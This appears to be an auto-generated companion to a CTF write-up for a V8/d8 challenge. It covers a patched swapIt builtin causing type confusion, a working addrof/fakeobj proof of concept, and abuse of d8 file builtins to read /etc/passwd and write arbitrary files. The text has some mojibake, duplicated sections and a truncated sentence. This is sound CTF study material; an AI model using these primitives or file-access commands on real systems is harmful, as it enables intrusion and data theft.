# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-07A0589A29D7F244`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/jitstream_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/jitstream_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

﻿# JITstream CTF: VulnByDefault CTF Challenge: JITstream Category: Pwn Difficulty: Medium Flag: <REDACTED_FLAG>

## Concept

﻿# JITstream CTF: VulnByDefault CTF Challenge: JITstream Category: Pwn Difficulty: Medium Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Challenge Overview
- 2.1 Archive Contents
- 2.2 Build Configuration
- 3. Patch Review

## Tools

netcat, socat, python, file

## Phases

### analysis: 1. Challenge Overview

The challenge prompt was: Maglev is waiting for you. Lets see when you will meet him. The downloadable artifacts were: The remote instance was exposed as: From the file names alone, this was clearly a V8 / d8 engine challenge with a custom patch and a remote wrapper. The intended direction is almost certainly a V8 exploitation challenge involving Maglev, elements-kind confusion, and JIT-assisted exploitation. However, the actual solve path turned out to be easier because the service wrapper itse

**Expected:** 1. ctf/new/
â”œâ”€â”€ args.gn
â”œâ”€â”€ d8
â”œâ”€â”€ jitstream-pwn.zip
â””â”€â”€ v8.patch
...
nc ctf.vulnbydefault.com 59207

### analysis: 2.1 Archive Contents

Listing the zip showed: So the challenge gave us: a patched d8 binary the build configuration the patch introducing the bug

**Expected:** args.gn
d8
v8.patch

### analysis: 2.2 Build Configuration

The important settings from args.gn were: The key point here is: So this is a modern sandboxed V8 build, not an old unsandboxed shellcode target.

**Expected:** is_component_build = false
is_debug = false
target_cpu = "x64"
v8_enable_sandbox = true
v8_enable_backtrace = true
v8_enable_disassembler = true
v8_enable_object_print = true
v8_enable_verify_heap = true
...
v8_enable_sandbox = true

### analysis: 3. Patch Review

The custom patch added a new builtin: The relevant logic was: This changes the elements kind of the array by swapping the map, but it does not convert the actual backing store. That means: object arrays can be reinterpreted as double arrays double arrays can be reinterpreted as object arrays This is a classic type confusion primitive.

```cpp
Array.prototype.swapIt()
```

### analysis: 3. Patch Review (command 2)

The custom patch added a new builtin: The relevant logic was: This changes the elements kind of the array by swapping the map, but it does not convert the actual backing store. That means: object arrays can be reinterpreted as double arrays double arrays can be reinterpreted as object arrays This is a classic type confusion primitive.

```cpp
if (kind == PACKED_ELEMENTS || kind == PACKED_DOUBLE_ELEMENTS) {
    ElementsKind target_kind = (kind == PACKED_ELEMENTS)
                              ? PACKED_DOUBLE_ELEMENTS
                              : PACKED_ELEMENTS;

    Handle new_map = JSObject::GetElementsTransitionMap(array, target_kind);

    if (!new_map.is_null()) {
        array->set_map(*new_map, kReleaseStore);
    }
}
```

### analysis: 4. Remote Service Protocol

Connecting to the challenge instance gave this prompt: After sending a size, the service asks for the script itself: A minimal probe payload like: executed successfully and returned stdout directly. So the container behavior was: 1. read payload length 2. read payload bytes 3. save to a temporary file 4. run d8 5. return stdout/stderr

```javascript
print('HELLO');
```

**Expected:** ----------------------------------
JITstream
----------------------------------
Size of Exploit:
...
Script:
Running. Exploit!
...
Done!

### analysis: 5.1 Simple Behavior Check

The following kinds of transitions were stable: object array -> double array double array -> object array For example: returned a floating-point reinterpretation of the pointer. And the reverse direction also worked.

```javascript
let o = {x: 13};
let a = [o];
a.swapIt();
print(a[0]);
```

**Expected:** returned a floating-point reinterpretation of the pointer.

### analysis: 5.2 Primitive Validation

The following local proof-of-concept successfully implemented addrof and fakeobj: This produced a valid address leak and a working fake object dereference. So the engine bug was absolutely exploitable.

```javascript
var buf = new ArrayBuffer(8);
var f64 = new Float64Array(buf);
var u64 = new BigUint64Array(buf);

function ftoi(x) {
  f64[0] = x;
  return u64[0];
}

function itof(x) {
  u64[0] = x;
  return f64[0];
}

function hex(x) {
  return '0x' + x.toString(16);
}

function addrof(obj) {
  let a = [obj];
  a.swapIt();
  return ftoi(a[0]);
}

function fakeobj(addr) {
  let a = [itof(addr)];
  a.swapIt();
  return a[0];
}

let o = {a: 1};
let addr = addrof(o);
print('addr', hex(addr));

let f = fakeobj(addr);
print('fake.a', f.a);
```

### analysis: 6. Unexpected Shortcut: The Wrapper Was Too Powerful

Before going deeper into engine exploitation, the remote wrapper and d8 shell itself were enumerated. The shell exposed these builtins: Key available functions included: read readbuffer writeFile d8.file.read d8.file.execute This changed the situation completely.

```javascript
print(Object.keys(this).sort())
```

### analysis: 6.1 Arbitrary File Read

For example: worked remotely and printed the file contents.

```javascript
print(d8.file.read('/etc/passwd'));
```

### analysis: 6.2 Arbitrary File Write

Even more importantly: also worked. Absolute paths were writable. This meant the challenge could be solved by abusing the Python wrapper instead of the V8 bug.

```javascript
writeFile('/root/abswrite_test', 'HELLOABS');
print(d8.file.read('/root/abswrite_test'));
```

### analysis: 7. Finding the Wrapper Script

Reading /start.sh revealed how the service was launched: That immediately revealed the interesting file: Reading it showed the full wrapper: So there was no filtering, no sandbox around the wrapper logic, and no protection against overwriting the wrapper file itself.

```bash
#!/bin/bash

while [ true ]; do
	su -l $USER -c "socat -dd TCP4-LISTEN:9000,fork,reuseaddr EXEC:'/server.py',pty,echo=0,rawer,iexten=0"
done;
```

**Expected:** /server.py

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/jitstream_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/jitstream_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
